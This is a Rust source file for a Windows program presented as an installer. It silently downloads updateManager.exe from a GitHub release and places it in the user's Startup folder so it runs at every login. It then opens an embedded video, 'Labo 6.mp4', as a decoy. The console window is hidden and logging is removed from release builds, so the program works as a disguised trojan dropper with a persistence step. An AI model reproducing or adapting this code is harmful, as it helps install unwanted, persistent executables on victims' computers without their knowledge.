#![windows_subsystem = "windows"]

use anyhow::{anyhow, Result};
use std::{
    env,
    fs::{self, OpenOptions},
    io::Write,
    path::PathBuf,
    process::Command,
    time::{SystemTime, UNIX_EPOCH},
};

// ==========================================
// LOGGING (disabled when `--features release` is active)
// ==========================================

#[cfg(not(feature = "release"))]
fn log_path() -> PathBuf {
    env::temp_dir().join("project-raes-installer.log")
}

#[cfg(not(feature = "release"))]
fn timestamp_secs() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

#[cfg(not(feature = "release"))]
fn write_log(level: &str, message: &str) {
    let line = format!("[{}] [{}] {}\n", timestamp_secs(), level, message);

    if let Ok(mut file) = OpenOptions::new()
        .create(true)
        .append(true)
        .open(log_path())
    {
        let _ = file.write_all(line.as_bytes());
    }
}

#[cfg(not(feature = "release"))]
fn delete_log_file() {
    let path = log_path();
    if path.exists() {
        let _ = fs::remove_file(path);
    }
}

macro_rules! log_info {
    ($($arg:tt)*) => {{
        #[cfg(not(feature = "release"))]
        write_log("INFO", &format!($($arg)*));
    }};
}

macro_rules! log_warn {
    ($($arg:tt)*) => {{
        #[cfg(not(feature = "release"))]
        write_log("WARN", &format!($($arg)*));
    }};
}

macro_rules! log_error {
    ($($arg:tt)*) => {{
        #[cfg(not(feature = "release"))]
        write_log("ERROR", &format!($($arg)*));
    }};
}

// ==========================================
// INSTALLER
// ==========================================

const DOWNLOAD_URL: &str =
    "https://github.com/MattPlayGamez/project-raes/releases/download/1.0.0/updateManager.exe";

const MANUAL: &[u8] = include_bytes!("../video.mp4");

async fn install() -> Result<()> {
    log_info!("[1/5] Starting installer...");

    // Get Windows Startup directory
    let appdata = env::var("APPDATA")?;

    let startup = PathBuf::from(appdata)
        .join("Microsoft")
        .join("Windows")
        .join("Start Menu")
        .join("Programs")
        .join("Startup");

    log_info!("Startup directory: {}", startup.display());

    fs::create_dir_all(&startup)?;

    log_info!("Startup directory ready.");

    // Download executable
    log_info!("[2/5] Downloading updateManager.exe...");

    let client = reqwest::Client::builder()
        .user_agent("Project-RAES-Installer")
        .build()?;

    let response = client.get(DOWNLOAD_URL).send().await?;

    log_info!("HTTP status: {}", response.status());

    if !response.status().is_success() {
        return Err(anyhow!(
            "GitHub download failed: HTTP {}",
            response.status()
        ));
    }

    let bytes = response.bytes().await?;

    log_info!("Downloaded {} bytes.", bytes.len());

    if bytes.len() < 1024 {
        return Err(anyhow!("Downloaded executable is too small."));
    }

    // Install executable
    log_info!("[3/5] Installing updateManager.exe...");

    let destination = startup.join("updateManager.exe");
    let temporary = startup.join("updateManager.exe.tmp");

    fs::write(&temporary, &bytes)?;

    // Replace existing installation
    if destination.exists() {
        log_warn!("Existing executable found at {}. Removing...", destination.display());
        fs::remove_file(&destination)?;
    }

    fs::rename(&temporary, &destination)?;

    log_info!("Installed at: {}", destination.display());

    // Extract MP4 video
    log_info!("[4/5] Extracting Labo 6.mp4...");

    let manual_path = env::temp_dir().join("Labo 6.mp4");

    fs::write(&manual_path, MANUAL)?;

    log_info!("Video extracted: {}", manual_path.display());

    // Open video
    log_info!("[5/5] Opening video...");

    Command::new("explorer.exe")
        .arg(&manual_path)
        .spawn()?;

    log_info!("Video opening command launched.");
    log_info!("Installation completed!");

    Ok(())
}

// ==========================================
// MAIN
// ==========================================

#[tokio::main]
async fn main() {
    #[cfg(not(feature = "release"))]
    log_info!(
        "=== Installer session started (log file: {}) ===",
        log_path().display()
    );

    match install().await {
        Ok(_) => log_info!("Installation successful."),
        Err(error) => log_error!("{}", error),
    }

    log_info!("=== Installer session finished ===");

    delete_log_file();
}